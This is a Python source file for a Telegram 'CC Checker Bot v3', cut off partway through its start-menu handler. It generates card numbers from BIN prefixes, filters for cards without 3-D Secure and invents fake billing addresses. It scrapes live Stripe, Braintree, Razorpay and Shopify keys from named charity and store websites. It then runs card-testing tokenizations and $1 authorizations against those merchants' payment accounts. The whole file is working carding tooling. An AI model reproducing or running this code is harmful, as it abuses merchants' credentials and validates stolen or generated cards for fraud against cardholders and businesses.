# cc_checker_bot.py — v3 (charge check + shopify + 3DS filter + sk_live scrape)
import re
import os
import random
import asyncio
import aiohttp
from io import BytesIO
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    ApplicationBuilder,
    CommandHandler,
    MessageHandler,
    CallbackQueryHandler,
    ContextTypes,
    filters,
)

BOT_TOKEN = os.environ["BOT_TOKEN"]

NON_VBV_PREFIXES = [
    "400115","400563","400906","401053","401178","402361","403764","404588","405412","406123",
    "407158","408234","409312","410001","411090","412167","413245","414322","415401","416478",
    "417556","418634","419712","420789","421867","422945","424023","425101","426178","427256",
    "428334","429412","430489","431567","432645","433723","434801","435878","436956","438034",
    "439112","440189","441267","442345","443423","444501","445578","446656","447734","448812",
    "449889","450967","452045","453123","454201","455278","456356","457434","458512","459589",
    "460667","461745","462823","463901","464978","466056","467134","468212","469289","470367",
    "471445","472523","473601","474678","475756","476834","477912","478989","480067","481145",
    "482223","483301","484378","485456","486534","487612","488689","489767","490845","491923",
    "493001","494078","495156","496234","497312","498389","499467",
]

# ─── Scrape Targets ───────────────────────────────────────────────
SCRAPE_TARGETS_DEFAULT = [
    "https://www.savethemanatee.org/donate/",
    "https://donate.wikimedia.org/",
    "https://www.khanacademy.org/donate",
    "https://www.doctorswithoutborders.org/donate",
    "https://www.aclu.org/donate",
    "https://www.eff.org/donate",
    "https://www.propublica.org/donate",
    "https://www.patreon.com/",
    "https://www.medium.com/",
]

SCRAPE_TARGETS_EXTRA = [
    "https://www.plannedparenthood.org/donate",
    "https://www.theatlantic.com/",
    "https://www.change.org/",
    "https://www.gofundme.com/",
    "https://www.kickstarter.com/",
    "https://www.indiegogo.com/",
    "https://store.steampowered.com/",
    "https://www.digitalocean.com/",
    "https://www.namecheap.com/",
    "https://www.squarespace.com/",
    "https://www.shopify.com/",
    "https://www.bigcartel.com/",
    "https://www.memberful.com/",
    "https://www.podia.com/",
    "https://www.teachable.com/",
]

# Shopify stores to try for gateway checks
SHOPIFY_STORES = [
    "https://allbirds.com",
    "https://gymshark.com",
    "https://fashionnova.com",
    "https://hauslabs.com",
    "https://chubbiesshorts.com",
    "https://tentree.com",
    "https://mvmtbrand.com",
    "https://puravidabracelets.com",
    "https://kirinstudio.com",
    "https://velasseafoods.com",
]

# ─── Key Pattern Registry ─────────────────────────────────────────
GATEWAY_KEY_PATTERNS: dict[str, list[str]] = {
    "stripe_pk": [
        r'pk_live_[a-zA-Z0-9]{20,110}',
        r'publishableKey["\s:=]+["\']?(pk_live_[a-zA-Z0-9]{20,110})',
        r'stripeKey["\s:=]+["\']?(pk_live_[a-zA-Z0-9]{20,110})',
        r'NEXT_PUBLIC_STRIPE[_A-Z]*["\s:=]+["\']?(pk_live_[a-zA-Z0-9]{20,110})',
    ],
    # secret key — sometimes leaked in JS bundles / env dumps
    "stripe_sk": [
        r'sk_live_[a-zA-Z0-9]{20,110}',
        r'secretKey["\s:=]+["\']?(sk_live_[a-zA-Z0-9]{20,110})',
        r'STRIPE_SECRET[_A-Z]*["\s:=]+["\']?(sk_live_[a-zA-Z0-9]{20,110})',
        r'apiKey["\s:=]+["\']?(sk_live_[a-zA-Z0-9]{20,110})',
    ],
    "braintree": [
        r'[a-z]+_production_[a-zA-Z0-9]{8,60}_[a-zA-Z0-9]{8,60}',
        r'tokenizationKey["\s:=]+["\']?([a-z]+_production_[a-zA-Z0-9]{8,60}_[a-zA-Z0-9]{8,60})',
    ],
    "razorpay": [
        r'rzp_live_[a-zA-Z0-9]{14,30}',
        r'key_id["\s:=]+["\']?(rzp_live_[a-zA-Z0-9]{14,30})',
    ],
    "shopify_token": [
        # Shopify storefront access token (public, 32 hex chars)
        r'["\']?X-Shopify-Storefront-Access-Token["\']?\s*[":,=]+\s*["\']?([a-f0-9]{32})',
        r'storefrontAccessToken["\s:=]+["\']?([a-f0-9]{32})',
        r'Shopify\.theme\.storefrontAccessToken\s*=\s*["\']([a-f0-9]{32})',
        # myshopify domain — used to construct API endpoint
        r'(https?://[a-zA-Z0-9\-]+\.myshopify\.com)',
        r'myshopify_domain["\s:=]+["\']?([a-zA-Z0-9\-]+\.myshopify\.com)',
    ],
}

# shared key cache
cached_keys: dict[str, str] = {}
user_state:  dict[int, str] = {}

# ─── Fake Address Generator ───────────────────────────────────────
_ADDR_DB: dict[str, dict] = {
    "US": {
        "first": ["James","John","Robert","Michael","William","David","Richard",
                  "Mary","Patricia","Jennifer","Linda","Barbara","Susan","Jessica"],
        "last":  ["Smith","Johnson","Williams","Brown","Jones","Garcia","Miller",
                  "Davis","Wilson","Martinez","Anderson","Taylor","Thomas","Jackson"],
        "state_city": {
            "CA": (["Los Angeles","San Francisco","San Diego","Sacramento"], "9"),
            "TX": (["Houston","Dallas","Austin","San Antonio"],             "7"),
            "NY": (["New York City","Buffalo","Albany","Rochester"],        "1"),
            "FL": (["Miami","Orlando","Tampa","Jacksonville"],              "3"),
            "IL": (["Chicago","Aurora","Naperville","Rockford"],            "6"),
        },
        "streets": ["Main St","Oak Ave","Maple Dr","Cedar Ln","Elm St","Park Blvd"],
        "phone":   "+1-{a}{b}{c}-{d}{e}{f}-{g}{h}{i}{j}",
        "zip_fn":  lambda prefix: f"{prefix}{random.randint(10000,99999)}"[:5],
    },
    "IN": {
        "first": ["Rahul","Priya","Amit","Sneha","Raj","Pooja","Vikram","Ananya"],
        "last":  ["Sharma","Patel","Singh","Kumar","Gupta","Shah","Verma","Joshi"],
        "state_city": {
            "MH": (["Mumbai","Pune","Nagpur"],    "4"),
            "DL": (["New Delhi","Dwarka"],        "11"),
            "KA": (["Bangalore","Mysore"],        "56"),
            "TN": (["Chennai","Coimbatore"],      "6"),
        },
        "streets": ["MG Road","Gandhi Nagar","Nehru Street","Station Road"],
        "phone":   "+91-{a}{b}{b}{c}{d}-{e}{f}{g}{h}{i}",
        "zip_fn":  lambda prefix: f"{prefix}{random.randint(10000,99999)}"[:6],
    },
    "GB": {
        "first": ["Oliver","Jack","Harry","George","Noah","Olivia","Emma"],
        "last":  ["Smith","Jones","Williams","Taylor","Brown","Davies"],
        "state_city": {
            "ENG": (["London","Manchester","Birmingham"], "EC"),
            "SCT": (["Edinburgh","Glasgow"],             "EH"),
        },
        "streets": ["High Street","Church Lane","Victoria Road","King Street"],
        "phone":   "+44-7{a}{b}{c}-{d}{e}{f}-{g}{h}{i}",
        "zip_fn":  lambda prefix: (
            f"{prefix}{random.randint(1,9)} "
            f"{random.randint(1,9)}"
            f"{random.choice('ABCDEFGHJKLMNPQRSTUVWXYZ')}"
            f"{random.choice('ABCDEFGHJKLMNPQRSTUVWXYZ')}"
        ),
    },
    "CA": {
        "first": ["Liam","Emma","Noah","Olivia","William","Ava"],
        "last":  ["Smith","Brown","Tremblay","Martin","Roy","Wilson"],
        "state_city": {
            "ON": (["Toronto","Ottawa","Hamilton"], "M"),
            "BC": (["Vancouver","Victoria"],       "V"),
            "QC": (["Montreal","Quebec City"],     "H"),
        },
        "streets": ["Maple Ave","Oak Street","Queen Street","King Street"],
        "phone":   "+1-{a}{b}{c}-{d}{e}{f}-{g}{h}{i}{j}",
        "zip_fn":  lambda prefix: (
            f"{prefix}{random.randint(0,9)}{random.choice('ABCDEFGHIJKLMNOPQRSTUVWXYZ')} "
            f"{random.randint(0,9)}{random.choice('ABCDEFGHIJKLMNOPQRSTUVWXYZ')}{random.randint(0,9)}"
        ),
    },
}

_DEFAULT_ADDR = {
    "first": ["Alex","Jordan","Morgan","Taylor","Casey"],
    "last":  ["Smith","Johnson","Williams","Brown","Jones"],
    "state_city": {"XX": (["Unknown City"], "00")},
    "streets": ["Main Street","Central Ave"],
    "phone": "+1-555-{a}{b}{c}-{d}{e}{f}{g}",
    "zip_fn": lambda prefix: f"{random.randint(10000,99999)}",
}

def fake_address(country_code: str) -> dict:
    db    = _ADDR_DB.get(country_code.upper(), _DEFAULT_ADDR)
    state = random.choice(list(db["state_city"].keys()))
    cities, zip_prefix = db["state_city"][state]
    city   = random.choice(cities)
    house  = random.randint(1, 999)
    street = random.choice(db["streets"])
    phone  = re.sub(r'\{[a-z]\}', lambda _: str(random.randint(0,9)), db["phone"])
    name   = f"{random.choice(db['first'])} {random.choice(db['last'])}"
    zipcode = db["zip_fn"](zip_prefix)
    return {
        "name":    name,
        "address": f"{house} {street}",
        "city":    city,
        "state":   state,
        "zip":     zipcode,
        "country": country_code.upper(),
        "phone":   phone,
    }

# ─── Luhn ─────────────────────────────────────────────────────────
def luhn_check(card_number: str) -> bool:
    digits = [int(d) for d in card_number if d.isdigit()]
    if not (13 <= len(digits) <= 19):
        return False
    total = 0
    for i, d in enumerate(digits[::-1]):
        if i % 2 == 1:
            d *= 2
            if d > 9:
                d -= 9
        total += d
    return total % 10 == 0

def luhn_complete(partial: str) -> str:
    digits = [int(d) for d in partial] + [0]
    total  = 0
    for i, d in enumerate(digits[::-1]):
        if i == 0:
            continue
        if i % 2 == 1:
            d *= 2
            if d > 9:
                d -= 9
        total += d
    digits[-1] = (10 - (total % 10)) % 10
    return "".join(str(d) for d in digits)

# ─── Generator ────────────────────────────────────────────────────
def generate_cc(bin_prefix: str, length: int = 16) -> str:
    pad    = length - 1 - len(bin_prefix)
    middle = "".join(str(random.randint(0,9)) for _ in range(max(pad, 0)))
    return luhn_complete(bin_prefix + middle)

def random_expiry():
    return str(random.randint(1,12)).zfill(2), str(random.randint(26,30))

def random_cvv(amex: bool = False) -> str:
    return "".join(str(random.randint(0,9)) for _ in range(4 if amex else 3))

def generate_batch(bin_prefix: str, count: int = 1000) -> list[dict]:
    is_amex = bin_prefix.startswith("3")
    cards, seen, attempts = [], set(), 0
    while len(cards) < count and attempts < count * 5:
        attempts += 1
        cc = generate_cc(bin_prefix)
        if cc in seen:
            continue
        seen.add(cc)
        m, y = random_expiry()
        cards.append({"card": cc, "month": m, "year": y, "cvv": random_cvv(is_amex)})
    return cards

# ─── VBV Detection ───────────────────────────────────────────────
def check_vbv(card: str, bin_data: dict) -> str:
    if card[:6] in NON_VBV_PREFIXES:
        return "non_vbv"
    if bin_data.get("prepaid"):
        return "non_vbv"
    if bin_data.get("type","").lower() == "debit" and bin_data.get("scheme","").lower() in ["visa","mastercard"]:
        return "likely_non_vbv"
    if any(x in bin_data.get("brand","").lower() for x in ["corporate","business","purchasing"]):
        return "non_vbv"
    return "vbv"

def vbv_label(status: str) -> str:
    return {
        "non_vbv":        "🟢 Non-VBV",
        "likely_non_vbv": "🟡 Likely Non-VBV",
        "vbv":            "🔴 VBV / 3DS",
    }.get(status, "🔴 VBV / 3DS")

# ─── BIN Lookup ───────────────────────────────────────────────────
async def bin_lookup(bin_number: str) -> dict:
    try:
        async with aiohttp.ClientSession() as s:
            async with s.get(
                f"https://lookup.binlist.net/{bin_number[:8]}",
                headers={"Accept-Version": "3"},
                timeout=aiohttp.ClientTimeout(total=5),
            ) as r:
                if r.status == 200:
                    return await r.json()
    except Exception:
        pass
    return {}

# ─── Brand Detection ──────────────────────────────────────────────
def detect_brand(number: str) -> str:
    n = number.replace(" ","").replace("-","")
    for brand, pattern in {
        "Visa":        r"^4[0-9]{12}(?:[0-9]{3})?$",
        "Mastercard":  r"^5[1-5][0-9]{14}$|^2(2[2-9][1-9]|[3-6][0-9]{2}|7[01][0-9]|720)[0-9]{12}$",
        "Amex":        r"^3[47][0-9]{13}$",
        "Discover":    r"^6(?:011|5[0-9]{2})[0-9]{12}$",
        "JCB":         r"^(?:2131|1800|35\d{3})\d{11}$",
        "Diners Club": r"^3(?:0[0-5]|[68][0-9])[0-9]{11}$",
        "UnionPay":    r"^(62[0-9]{14,17})$",
    }.items():
        if re.match(pattern, n):
            return brand
    return "Unknown"

# ─── Multi-Gateway Key Scraper ────────────────────────────────────
async def scrape_one_all(session: aiohttp.ClientSession, url: str) -> dict[str, str]:
    found: dict[str, str] = {}
    try:
        headers = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124.0 Safari/537.36",
            "Accept":     "text/html,application/xhtml+xml,*/*;q=0.8",
        }
        async with session.get(url, headers=headers, timeout=aiohttp.ClientTimeout(total=10)) as r:
            if r.status != 200:
                return found
            text = await r.text()
            for gw, patterns in GATEWAY_KEY_PATTERNS.items():
                if gw in found:
                    continue
                for pat in patterns:
                    m = re.search(pat, text)
                    if m:
                        key = (m.group(1) if m.lastindex else m.group(0)).strip("\"' ")
                        # basic prefix sanity
                        prefix_map = {
                            "stripe_pk":     "pk_live_",
                            "stripe_sk":     "sk_live_",
                            "braintree":     "_production_",
                            "razorpay":      "rzp_live_",
                            "shopify_token": "",
                        }
                        prefix = prefix_map.get(gw, "")
                        if prefix in key or prefix == "":
                            found[gw] = key
                            break
    except Exception:
        pass
    return found

async def scrape_all_gateways(targets: list[str], progress_msg=None) -> dict:
    keys:     dict[str, str] = {}
    found_at: dict[str, str] = {}
    tried = 0

    async with aiohttp.ClientSession() as session:
        for url in targets:
            tried += 1
            if len(keys) >= len(GATEWAY_KEY_PATTERNS):
                break
            if progress_msg:
                try:
                    await progress_msg.edit_text(
                        f"🔑 *Gateway keys dhundh raha hun...*\n\n"
                        f"Sites tried: `{tried}/{len(targets)}`\n"
                        f"Current: `{url[:45]}`\n"
                        f"Found: `{', '.join(keys.keys()) or 'none'}`",
                        parse_mode="Markdown",
                    )
                except Exception:
                    pass
            batch = await scrape_one_all(session, url)
            for gw, key in batch.items():
                if gw not in keys:
                    keys[gw]     = key
                    found_at[gw] = url

    for gw, key in keys.items():
        cached_keys[gw] = key

    return {"keys": keys, "tried": tried, "found_at": found_at}

# ─── Result Tiers ─────────────────────────────────────────────────
# CHARGED   — sk_live_ auth/charge succeeded (best signal)
# LIVE       — pk tokenization OK, non-VBV confirmed
# REQUIRES_3DS — requires_action returned (3DS challenge triggered)
# DEAD       — card error codes (wrong number, expired, etc.)
# UNKNOWN    — ambiguous / network error

TIER_ICONS = {
    "CHARGED":      "💚",
    "LIVE":         "✅",
    "REQUIRES_3DS": "🔵",
    "DEAD":         "❌",
    "UNKNOWN":      "⚠️",
    "NO_KEY":       "🔑",
}

STRIPE_LIVE_CODES    = {"card_declined","insufficient_funds","do_not_honor","transaction_not_allowed",
                        "card_not_supported","currency_not_supported","duplicate_transaction"}
STRIPE_DEAD_CODES    = {"incorrect_number","invalid_number","invalid_expiry_month","invalid_expiry_year",
                        "invalid_cvc","expired_card","lost_card","stolen_card"}
STRIPE_3DS_STATUSES  = {"requires_action","requires_source_action"}

# ─── Stripe — tokenize only (pk_live_) ───────────────────────────
async def gw_stripe_pk(session: aiohttp.ClientSession, card: dict) -> dict:
    key = cached_keys.get("stripe_pk")
    if not key:
        return {"tier": "NO_KEY", "msg": "No PK Key", "gateway": "Stripe PK"}
    data = {
        "type":                  "card",
        "card[number]":          card["card"],
        "card[exp_month]":       card["month"],
        "card[exp_year]":        "20" + card["year"],
        "card[cvc]":             card["cvv"],
        "billing_details[name]": "John Doe",
    }
    headers = {
        "Authorization": f"Bearer {key}",
        "Content-Type":  "application/x-www-form-urlencoded",
    }
    try:
        async with session.post(
            "https://api.stripe.com/v1/payment_methods",
            data=data, headers=headers,
            timeout=aiohttp.ClientTimeout(total=10),
        ) as r:
            resp = await r.json()
            if r.status == 200 and resp.get("id"):
                return {"tier": "LIVE", "msg": "Tokenized ✅", "gateway": "Stripe PK"}
            err  = resp.get("error", {})
            code = err.get("code","")
            msg  = err.get("message","unknown")[:60]
            if code in STRIPE_LIVE_CODES:
                return {"tier": "LIVE",    "msg": msg, "gateway": "Stripe PK"}
            if code in STRIPE_DEAD_CODES:
                return {"tier": "DEAD",    "msg": msg, "gateway": "Stripe PK"}
            return {"tier": "UNKNOWN", "msg": msg, "gateway": "Stripe PK"}
    except asyncio.TimeoutError:
        return {"tier": "UNKNOWN", "msg": "Timeout", "gateway": "Stripe PK"}
    except Exception as e:
        return {"tier": "UNKNOWN", "msg": str(e)[:40], "gateway": "Stripe PK"}

# ─── Stripe — charge attempt (sk_live_) ──────────────────────────
async def gw_stripe_sk(session: aiohttp.ClientSession, card: dict) -> dict:
    key = cached_keys.get("stripe_sk")
    if not key:
        return {"tier": "NO_KEY", "msg": "No SK Key", "gateway": "Stripe SK"}

    # Step 1 — create PaymentMethod
    pm_data = {
        "type":              "card",
        "card[number]":      card["card"],
        "card[exp_month]":   card["month"],
        "card[exp_year]":    "20" + card["year"],
        "card[cvc]":         card["cvv"],
    }
    headers = {
        "Authorization": f"Bearer {key}",
        "Content-Type":  "application/x-www-form-urlencoded",
    }
    try:
        async with session.post(
            "https://api.stripe.com/v1/payment_methods",
            data=pm_data, headers=headers,
            timeout=aiohttp.ClientTimeout(total=10),
        ) as r:
            pm_resp = await r.json()
            if r.status != 200 or not pm_resp.get("id"):
                err  = pm_resp.get("error",{})
                code = err.get("code","")
                msg  = err.get("message","unknown")[:60]
                tier = "DEAD" if code in STRIPE_DEAD_CODES else "UNKNOWN"
                return {"tier": tier, "msg": msg, "gateway": "Stripe SK"}
            pm_id = pm_resp["id"]

        # Step 2 — create + confirm PaymentIntent ($1 USD)
        pi_data = {
            "amount":               "100",
            "currency":             "usd",
            "payment_method":       pm_id,
            "confirm":              "true",
            "capture_method":       "manual",           # authorize only, don't capture
            "return_url":           "https://example.com",
        }
        async with session.post(
            "https://api.stripe.com/v1/payment_intents",
            data=pi_data, headers=headers,
            timeout=aiohttp.ClientTimeout(total=12),
        ) as r:
            pi_resp = await r.json()
            status  = pi_resp.get("status","")
            if status == "requires_capture":
                # auth succeeded — cancel immediately so no actual charge
                pi_id = pi_resp["id"]
                await session.post(
                    f"https://api.stripe.com/v1/payment_intents/{pi_id}/cancel",
                    headers=headers,
                    timeout=aiohttp.ClientTimeout(total=5),
                )
                return {"tier": "CHARGED", "msg": "$1 Auth OK — Canceled ✅", "gateway": "Stripe SK"}
            if status in STRIPE_3DS_STATUSES:
                return {"tier": "REQUIRES_3DS", "msg": "3DS Challenge Required 🔵", "gateway": "Stripe SK"}
            if status == "succeeded":
                return {"tier": "CHARGED", "msg": "Charged $1 ✅", "gateway": "Stripe SK"}
            err  = pi_resp.get("last_payment_error", pi_resp.get("error", {}))
            code = err.get("code","")
            msg  = err.get("message","unknown")[:60]
            if code in STRIPE_LIVE_CODES:
                return {"tier": "LIVE",    "msg": msg, "gateway": "Stripe SK"}
            if code in STRIPE_DEAD_CODES:
                return {"tier": "DEAD",    "msg": msg, "gateway": "Stripe SK"}
            return {"tier": "UNKNOWN", "msg": f"status={status} {msg}", "gateway": "Stripe SK"}
    except asyncio.TimeoutError:
        return {"tier": "UNKNOWN", "msg": "Timeout", "gateway": "Stripe SK"}
    except Exception as e:
        return {"tier": "UNKNOWN", "msg": str(e)[:40], "gateway": "Stripe SK"}

# ─── Shopify Checker ──────────────────────────────────────────────
async def gw_shopify(session: aiohttp.ClientSession, card: dict) -> dict:
    """
    Uses Shopify Storefront API to attempt a card tokenization.
    Requires shopify_token (storefront access token) + myshopify domain.
    Falls back to scraping a Shopify store from SHOPIFY_STORES list.
    """
    token  = cached_keys.get("shopify_token")
    domain = cached_keys.get("shopify_domain")  # e.g. "store.myshopify.com"

    # auto-discover if not cached
    if not token or not domain:
        result = await _discover_shopify(session)
        if not result:
            return {"tier": "NO_KEY", "msg": "No Shopify token found", "gateway": "Shopify"}
        token, domain = result
        cached_keys["shopify_token"]  = token
        cached_keys["shopify_domain"] = domain

    # Shopify Storefront API — card tokenization via checkout
    endpoint = f"https://{domain}/api/2023-10/graphql.json"
    headers  = {
        "X-Shopify-Storefront-Access-Token": token,
        "Content-Type": "application/json",
    }
    # Step 1 — create checkout
    create_query = """
    mutation {
      checkoutCreate(input: {
        lineItems: [],
        email: "test@example.com"
      }) {
        checkout { id webUrl }
        checkoutUserErrors { code field message }
      }
    }
    """
    try:
        async with session.post(
            endpoint, json={"query": create_query}, headers=headers,
            timeout=aiohttp.ClientTimeout(total=10),
        ) as r:
            resp    = await r.json()
            errors  = (resp.get("data",{}).get("checkoutCreate",{}) or {}).get("checkoutUserErrors",[])
            checkout = (resp.get("data",{}).get("checkoutCreate",{}) or {}).get("checkout")
            if errors or not checkout:
                err_msg = errors[0]["message"] if errors else "No checkout created"
                return {"tier": "UNKNOWN", "msg": err_msg[:60], "gateway": "Shopify"}
            checkout_id = checkout["id"]

        # Step 2 — apply credit card payment
        addr = fake_address("US")
        payment_query = f"""
        mutation {{
          checkoutCompleteWithCreditCardV2(
            checkoutId: "{checkout_id}"
            payment: {{
              paymentAmount: {{ amount: "0.00", currencyCode: USD }}
              idempotencyKey: "{checkout_id}"
              billingAddress: {{
                firstName: "{addr['name'].split()[0]}"
                lastName:  "{addr['name'].split()[-1]}"
                address1:  "{addr['address']}"
                city:      "{addr['city']}"
                province:  "{addr['state']}"
                country:   "US"
                zip:       "{addr['zip']}"
              }}
              creditCardNumber: "{card['card']}"
              sessionId: "stub"
              vaultId:   "stub"
            }}
          ) {{
            payment {{ id ready errorMessage }}
            checkoutUserErrors {{ code field message }}
          }}
        }}
        """
        async with session.post(
            endpoint, json={"query": payment_query}, headers=headers,
            timeout=aiohttp.ClientTimeout(total=10),
        ) as r:
            resp   = await r.json()
            result = (resp.get("data",{}).get("checkoutCompleteWithCreditCardV2",{}) or {})
            errs   = result.get("checkoutUserErrors",[])
            pay    = result.get("payment",{}) or {}

            if pay.get("ready"):
                return {"tier": "CHARGED", "msg": "Shopify Checkout ✅", "gateway": "Shopify"}

            err_msg = pay.get("errorMessage","")
            if errs:
                err_msg = errs[0].get("message","unknown")

            err_lower = err_msg.lower()
            if any(x in err_lower for x in ["declined","insufficient","do not honor"]):
                return {"tier": "LIVE",    "msg": err_msg[:60], "gateway": "Shopify"}
            if any(x in err_lower for x in ["invalid","expired","number","cvc"]):
                return {"tier": "DEAD",    "msg": err_msg[:60], "gateway": "Shopify"}
            if "3d" in err_lower or "authentication" in err_lower:
                return {"tier": "REQUIRES_3DS", "msg": err_msg[:60], "gateway": "Shopify"}
            return {"tier": "UNKNOWN", "msg": (err_msg or "No clear result")[:60], "gateway": "Shopify"}
    except asyncio.TimeoutError:
        return {"tier": "UNKNOWN", "msg": "Timeout", "gateway": "Shopify"}
    except Exception as e:
        return {"tier": "UNKNOWN", "msg": str(e)[:40], "gateway": "Shopify"}

async def _discover_shopify(session: aiohttp.ClientSession) -> tuple[str,str] | None:
    """Scrape SHOPIFY_STORES list to find a valid storefront token + domain."""
    headers = {"User-Agent": "Mozilla/5.0"}
    for store_url in SHOPIFY_STORES:
        try:
            # check /meta.json for Shopify confirmation
            async with session.get(
                f"{store_url}/meta.json", headers=headers,
                timeout=aiohttp.ClientTimeout(total=6),
            ) as r:
                if r.status != 200:
                    continue
                meta = await r.json()
                # extract myshopify domain
                domain = meta.get("myshopify_domain","")
                if not domain:
                    continue

            # check JS bundle for storefront token
            async with session.get(
                store_url, headers=headers,
                timeout=aiohttp.ClientTimeout(total=8),
            ) as r:
                if r.status != 200:
                    continue
                text = await r.text()
                for pat in GATEWAY_KEY_PATTERNS["shopify_token"]:
                    m = re.search(pat, text)
                    if m:
                        token = (m.group(1) if m.lastindex else m.group(0)).strip("\"' ")
                        if re.match(r'^[a-f0-9]{32}$', token):
                            return token, domain
        except Exception:
            continue
    return None

# ─── Braintree ────────────────────────────────────────────────────
async def gw_braintree(session: aiohttp.ClientSession, card: dict) -> dict:
    key = cached_keys.get("braintree")
    if not key:
        return {"tier": "NO_KEY", "msg": "No Key", "gateway": "Braintree"}
    gql = """
    mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) {
      tokenizeCreditCard(input: $input) {
        paymentMethod {
          id details { ... on CreditCardDetails { last4 } }
        }
      }
    }
    """
    variables = {"input": {"creditCard": {
        "number":          card["card"],
        "expirationMonth": card["month"],
        "expirationYear":  "20" + card["year"],
        "cvv":             card["cvv"],
    }}}
    headers = {
        "Authorization":     f"Bearer {key}",
        "Braintree-Version": "2018-05-10",
        "Content-Type":      "application/json",
    }
    try:
        async with session.post(
            "https://payments.braintree-api.com/graphql",
            json={"query": gql, "variables": variables},
            headers=headers, timeout=aiohttp.ClientTimeout(total=10),
        ) as r:
            resp = await r.json()
            if "errors" in resp:
                msg = resp["errors"][0].get("message","unknown").lower()
                tier = "DEAD" if any(x in msg for x in ["invalid","expired","luhn"]) else "UNKNOWN"
                return {"tier": tier, "msg": resp["errors"][0].get("message","")[:60], "gateway": "Braintree"}
            pm = (resp.get("data") or {}).get("tokenizeCreditCard",{}).get("paymentMethod")
            if pm:
                return {"tier": "LIVE", "msg": "Tokenized ✅", "gateway": "Braintree"}
            return {"tier": "UNKNOWN", "msg": "No data", "gateway": "Braintree"}
    except asyncio.TimeoutError:
        return {"tier": "UNKNOWN", "msg": "Timeout", "gateway": "Braintree"}
    except Exception as e:
        return {"tier": "UNKNOWN", "msg": str(e)[:40], "gateway": "Braintree"}

# ─── Run All Gateways ─────────────────────────────────────────────
GW_FUNCS = {
    "stripe_sk":  gw_stripe_sk,   # charge attempt first (best)
    "stripe_pk":  gw_stripe_pk,   # tokenize fallback
    "shopify":    gw_shopify,
    "braintree":  gw_braintree,
}

async def run_all_gateways(card: dict) -> dict:
    """
    Returns {
        "best_tier":  str,          # highest tier across all gateways
        "results":    [dict, ...],  # per-gateway results
        "text":       str,          # formatted display block
    }
    """
    async with aiohttp.ClientSession() as session:
        tasks   = {gw_id: GW_FUNCS[gw_id](session, card) for gw_id in GW_FUNCS}
        results = await asyncio.gather(*tasks.values(), return_exceptions=True)

    tier_rank = {"CHARGED": 5, "LIVE": 4, "REQUIRES_3DS": 3, "UNKNOWN": 2, "DEAD": 1, "NO_KEY": 0}
    best_tier = "DEAD"
    rows      = []

    for (gw_id, _), result in zip(tasks.items(), results):
        if isinstance(result, Exception):
            r = {"tier": "UNKNOWN", "msg": "Error", "gateway": gw_id}
        else:
            r = result
        rows.append(r)
        if tier_rank.get(r["tier"],0) > tier_rank.get(best_tier,0):
            best_tier = r["tier"]

    lines = ["**🌐 Gateway Results:**"]
    for r in rows:
        icon = TIER_ICONS.get(r["tier"],"⚠️")
        gw   = r.get("gateway", "?")
        msg  = r.get("msg","?")
        lines.append(f"`{gw:<14}` {icon} `{msg}`")

    return {"best_tier": best_tier, "results": rows, "text": "\n".join(lines)}

# ─── CC Parsing ───────────────────────────────────────────────────
def parse_cc_input(text: str) -> dict | None:
    parts   = re.split(r"[|\s/]+", text.strip())
    cleaned = re.sub(r"[\s\-]","", parts[0]) if parts else ""
    if not cleaned.isdigit() or not (13 <= len(cleaned) <= 19):
        return None
    return {
        "card":  cleaned,
        "month": parts[1] if len(parts) > 1 else "??",
        "year":  parts[2] if len(parts) > 2 else "??",
        "cvv":   parts[3] if len(parts) > 3 else "???",
    }

def parse_bulk_cc_input(text: str) -> list[dict]:
    cards = []
    for line in text.splitlines():
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        parsed = parse_cc_input(line)
        if parsed:
            cards.append(parsed)
    return cards

# ─── Result Builder ───────────────────────────────────────────────
def build_result(parsed: dict, luhn: bool, bin_data: dict,
                 gw_result: dict | None = None, addr: dict | None = None) -> str:
    card         = parsed["card"]
    b            = bin_data
    country_code = b.get("country",{}).get("alpha2","US")
    if addr is None:
        addr = fake_address(country_code)

    best_tier  = gw_result["best_tier"] if gw_result else "UNKNOWN"
    tier_icon  = TIER_ICONS.get(best_tier,"⚠️")
    vbv_status = check_vbv(card, b)

    lines = [
        f"{tier_icon} **{best_tier}** | 💳 `{card[:6]}{'x'*(len(card)-10)}{card[-4:]}`\n",
        f"**Luhn:** {'✅ Valid' if luhn else '❌ Invalid'}",
        f"**3DS/VBV:** {vbv_label(vbv_status)}",
        f"**Brand:** {b.get('brand', detect_brand(card))}",
        f"**Scheme:** {b.get('scheme','?').upper()}",
        f"**Type:** {b.get('type','?').capitalize()}",
        f"**Prepaid:** {'Yes' if b.get('prepaid') else 'No'}\n",
        f"**Expiry:** {parsed['month']}/{parsed['year']} | **CVV:** {parsed['cvv']}\n",
        f"**Bank:** {b.get('bank',{}).get('name','?')}",
        f"**Country:** {b.get('country',{}).get('emoji','')} "
            f"{b.get('country',{}).get('name','?')} "
            f"({b.get('country',{}).get('currency','?')})\n",
        "**📍 Fake Billing Address:**",
        f"`Name:    {addr['name']}`",
        f"`Address: {addr['address']}`",
        f"`City:    {addr['city']}, {addr['state']}`",
        f"`ZIP:     {addr['zip']}`",
        f"`Country: {addr['country']}`",
        f"`Phone:   {addr['phone']}`",
    ]
    if gw_result:
        lines.append("")
        lines.append(gw_result["text"])

    return "\n".join(lines)

# ─── Keyboards ────────────────────────────────────────────────────
def main_menu() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [
            InlineKeyboardButton("🔍 Check CC",   callback_data="menu_chk"),
            InlineKeyboardButton("📋 Bulk Check", callback_data="menu_bulk"),
        ],
        [
            InlineKeyboardButton("⚙️ Generate",   callback_data="menu_gen"),
            InlineKeyboardButton("🤖 Auto Mode",  callback_data="menu_auto"),
        ],
        [
            InlineKeyboardButton("🔄 Scrape Keys", callback_data="menu_scrape"),
            InlineKeyboardButton("ℹ️ Help",         callback_data="menu_help"),
        ],
    ])

def back_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([[InlineKeyboardButton("🔙 Back", callback_data="menu_main")]])

# ─── /start ───────────────────────────────────────────────────────
async def start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    user_state.pop(update.effective_user.id, None)
    text = (
        "👾 *CC Checker Bot v3*\n"
        "━━━━━━━━━━━━━━━━━━━━━\n"
        "💚 CHARGED — Auth/$1 success (best)\n"
        "✅ LIVE    — Tokenized, non-VBV\n"
        "🔵 3DS     — 3DS challenge triggered\n"
